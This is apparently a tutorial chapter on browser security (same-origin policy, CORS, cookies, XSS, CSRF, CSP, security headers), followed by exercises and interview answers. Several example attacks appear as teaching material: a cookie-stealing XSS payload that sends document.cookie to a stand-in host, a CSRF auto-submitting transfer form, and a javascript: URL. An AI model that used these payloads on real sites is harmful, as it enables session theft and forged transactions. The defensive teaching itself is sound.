# 5. Browser security: CORS, cookies, XSS, CSRF, CSP

Browsers run code from many sites side by side. Their security model rests on one rule, the **same-origin policy**, plus a set of opt-in headers you control.

## Origins and the same-origin policy

An **origin** = scheme + host + port.

| URL | Same origin as `https://shop.com`? |
|---|---|
| `https://shop.com/cart` | ✅ (path doesn't matter) |
| `http://shop.com` | ❌ scheme |
| `https://api.shop.com` | ❌ host (subdomain) |
| `https://shop.com:8443` | ❌ port |

JavaScript on origin A can **send** requests to origin B, but cannot **read** the responses unless B allows it via CORS. Cookies, `localStorage` and the DOM are isolated per origin (cookies per *site*, i.e. registrable domain).

"Site" vs "origin": `api.shop.com` and `www.shop.com` are **same-site** (same registrable domain `shop.com`) but **cross-origin**. `SameSite` cookies are about sites; CORS is about origins.

## CORS: letting another origin read your API

```mermaid
sequenceDiagram
  participant B as Browser (app.shop.com)
  participant API as api.shop.com
  B->>API: OPTIONS /products (preflight)<br/>Origin: https://app.shop.com<br/>Access-Control-Request-Method: POST<br/>Access-Control-Request-Headers: authorization, content-type
  API-->>B: 204<br/>Access-Control-Allow-Origin: https://app.shop.com<br/>Access-Control-Allow-Methods: GET, POST, PATCH, DELETE<br/>Access-Control-Allow-Headers: Authorization, Content-Type<br/>Access-Control-Max-Age: 600
  B->>API: POST /products (actual request, with Origin)
  API-->>B: 201 + Access-Control-Allow-Origin: https://app.shop.com
  Note over B: JS can now read the response
```

- **Simple requests** (GET/HEAD/POST with form-like content types and no custom headers) skip the preflight; everything else (JSON bodies, `Authorization` header, PUT/DELETE) is preflighted.
- `Access-Control-Allow-Origin: *` cannot be combined with credentials (cookies). With credentials you must echo a specific origin and send `Access-Control-Allow-Credentials: true`.
- **Never reflect the `Origin` header blindly**: that is equivalent to `*` with credentials, letting any site read your users' data. Use an allow-list (as `examples/server.mjs` does) and add `Vary: Origin`.
- CORS is **not** a server-side protection: `curl` ignores it. It only controls what browsers let *other sites' JavaScript* read. Authorization is still required.

## Cookies, revisited for security

```http
Set-Cookie: __Host-sid=7f2c…; Path=/; Secure; HttpOnly; SameSite=Lax
```

| Threat | Cookie defence |
|---|---|
| XSS stealing the session | `HttpOnly` |
| Network sniffing | `Secure` (+ HSTS) |
| CSRF | `SameSite=Lax` or `Strict` |
| Subdomain takeover overwriting cookies | `__Host-` prefix |

`SameSite=Lax` (the default in modern browsers) sends the cookie on top-level navigations with safe methods (clicking a link) but not on cross-site POSTs, iframes or `fetch` from other sites.

## XSS (cross-site scripting)

An attacker gets their JavaScript to run in your page, in your users' sessions: it can read the page, call your API as the user, steal non-HttpOnly tokens, or show a fake login form.

| Type | How the script gets in |
|---|---|
| **Stored** | saved in the DB (a product review `<script>…`) and rendered to every visitor |
| **Reflected** | echoed from the URL (`/search?q=<script>…`) |
| **DOM-based** | client-side JS writes untrusted data into the DOM (`el.innerHTML = location.hash`) |

```js
// ❌ DOM XSS
reviewEl.innerHTML = review.body;          // body = '<img src=x onerror="fetch(`https://evil.io?c=`+document.cookie)">'

// ✅ treat it as text
reviewEl.textContent = review.body;
```

```tsx
// React escapes by default:
<p>{review.body}</p>                                        // ✅ safe
<p dangerouslySetInnerHTML={{ __html: review.body }} />     // ❌ unless sanitized with DOMPurify
<a href={user.website}>site</a>                             // ⚠️ "javascript:alert(1)" URLs: validate scheme (http/https only)
```

Angular (`[innerHTML]` is sanitized), Vue (`v-html` is not), Django and Jinja templates (autoescape on) all escape by default; vulnerabilities appear when you bypass it. **Defences:** context-aware output encoding (framework defaults), sanitize rich HTML with DOMPurify, validate URLs, `HttpOnly` cookies, and a strict **CSP** as a second wall.

## CSRF (cross-site request forgery)

A malicious site makes the victim's browser send a request to your site **with the victim's cookies**:

```html
<!-- on evil.example -->
<form action="https://bank.example/transfer" method="POST">
  <input type="hidden" name="to" value="attacker"><input type="hidden" name="amount" value="50000">
</form>
<script>document.forms[0].submit()</script>
```

| Defence | Notes |
|---|---|
| `SameSite=Lax/Strict` cookies | blocks the cross-site POST above in modern browsers |
| **CSRF tokens** (synchronizer or double-submit) | Django, Rails, Spring Security, Laravel do it by default for forms |
| Check `Origin` / `Sec-Fetch-Site` headers | reject state-changing requests from other sites |
| Token auth in `Authorization` header (not cookies) | not sent automatically, so not CSRF-able (but then XSS matters more) |
| Never change state with GET | |

## Content Security Policy (CSP)

CSP tells the browser which sources of scripts, styles, images, frames etc. are allowed. Even if an attacker injects `<script>`, the browser refuses to run it.

```http
Content-Security-Policy:
  default-src 'self';
  script-src 'self' 'nonce-r4nd0m' 'strict-dynamic';
  style-src 'self';
  img-src 'self' data: https://images.shopcdn.com;
  connect-src 'self' https://api.shop.com;
  frame-ancestors 'none';
  base-uri 'none';
  form-action 'self';
  object-src 'none';
  upgrade-insecure-requests
```

- Use **nonces** (a fresh random value per response, added to your `<script nonce="…">` tags) instead of `'unsafe-inline'`.
- Roll out with `Content-Security-Policy-Report-Only` plus a reporting endpoint, fix violations, then enforce.
- `frame-ancestors 'none'` replaces `X-Frame-Options: DENY` for **clickjacking** protection (your page cannot be framed by others).
- For JSON APIs, `default-src 'none'; frame-ancestors 'none'` is enough (see the example).

## Security headers cheat sheet

| Header | Value | Protects against |
|---|---|---|
| `Strict-Transport-Security` | `max-age=63072000; includeSubDomains; preload` | protocol downgrade, cookie theft over HTTP |
| `Content-Security-Policy` | see above | XSS, clickjacking, data injection |
| `X-Content-Type-Options` | `nosniff` | MIME sniffing (a "text file" executed as script) |
| `Referrer-Policy` | `strict-origin-when-cross-origin` (or `no-referrer`) | leaking URLs with tokens to third parties |
| `Permissions-Policy` | `camera=(), microphone=(), geolocation=()` | abuse of powerful browser features |
| `Cross-Origin-Opener-Policy` | `same-origin` | cross-window attacks (and enables cross-origin isolation) |
| `Cross-Origin-Resource-Policy` | `same-origin` | other sites embedding your resources (Spectre-style leaks) |
| `Cache-Control` | `no-store` on sensitive pages | data left in shared/browser caches |

`X-XSS-Protection` is obsolete (remove it). Check a site with [securityheaders.com](https://securityheaders.com) or Mozilla Observatory. Express apps get most of these from `helmet`; Spring Security sets sensible defaults.

## Storing tokens in the browser

| Storage | XSS can steal it? | Sent automatically (CSRF risk)? | Verdict |
|---|---|---|---|
| `localStorage` / `sessionStorage` | ✅ yes | no | avoid for long-lived tokens |
| JS memory (variable) | yes, while the page lives | no | OK for short access tokens with silent refresh |
| `HttpOnly; Secure; SameSite` cookie | ❌ no (but XSS can still *use* it while on the page) | yes → add SameSite/CSRF defences | **preferred** (BFF pattern) |

## Exercises

1. Your SPA on `https://app.shop.com` calls `https://api.shop.com` with a cookie session and gets a CORS error. Which response headers must the API send?
2. A product review renders `<b>Great</b>` as bold text, so reviews are being inserted with `innerHTML`. What attack is possible and what are two fixes?
3. Write a CSP for a static marketing site that loads its own JS/CSS, images from `https://img.cdn.com`, and must not be framed.

::: details Solutions
1. `Access-Control-Allow-Origin: https://app.shop.com` (exact, not `*`), `Access-Control-Allow-Credentials: true`, `Vary: Origin`, and on the preflight `Access-Control-Allow-Methods` / `Access-Control-Allow-Headers` for what the SPA sends. The cookie also needs `SameSite=None; Secure` if the sites are cross-site (here they are same-site, so `Lax` works for most requests). The SPA must use `fetch(url, { credentials: 'include' })`.
2. Stored XSS: an attacker posts a review with `<img src=x onerror=…>` that runs in every visitor's session. Fixes: render with `textContent` / framework escaping (or sanitize with DOMPurify allowing only `b`, `i`, `p`), and add a strict CSP without `'unsafe-inline'`.
3. `Content-Security-Policy: default-src 'self'; img-src 'self' https://img.cdn.com; object-src 'none'; base-uri 'none'; frame-ancestors 'none'; form-action 'self'; upgrade-insecure-requests`
:::

## Interview questions

::: details What is the same-origin policy?
A browser rule that scripts from one origin (scheme + host + port) cannot read data from another origin, isolating DOM, storage and responses between sites.
:::

::: details What is CORS and does it protect your API?
A mechanism by which a server tells browsers which other origins may read its responses. It relaxes the same-origin policy; it does not protect the API from non-browser clients, so authentication and authorization are still required.
:::

::: details XSS vs CSRF?
XSS runs attacker script inside your site (it can do anything the user can, read data included). CSRF makes the user's browser send an unwanted request to your site using their cookies, without reading the response.
:::

::: details How do you prevent XSS?
Output encoding via framework defaults, never inserting untrusted HTML (or sanitizing it), validating URLs, HttpOnly cookies, and a strict nonce-based CSP.
:::

::: details What does SameSite do?
Controls whether cookies are sent on cross-site requests: Strict never, Lax only on top-level safe navigations, None always (requires Secure). It is a strong CSRF mitigation.
:::
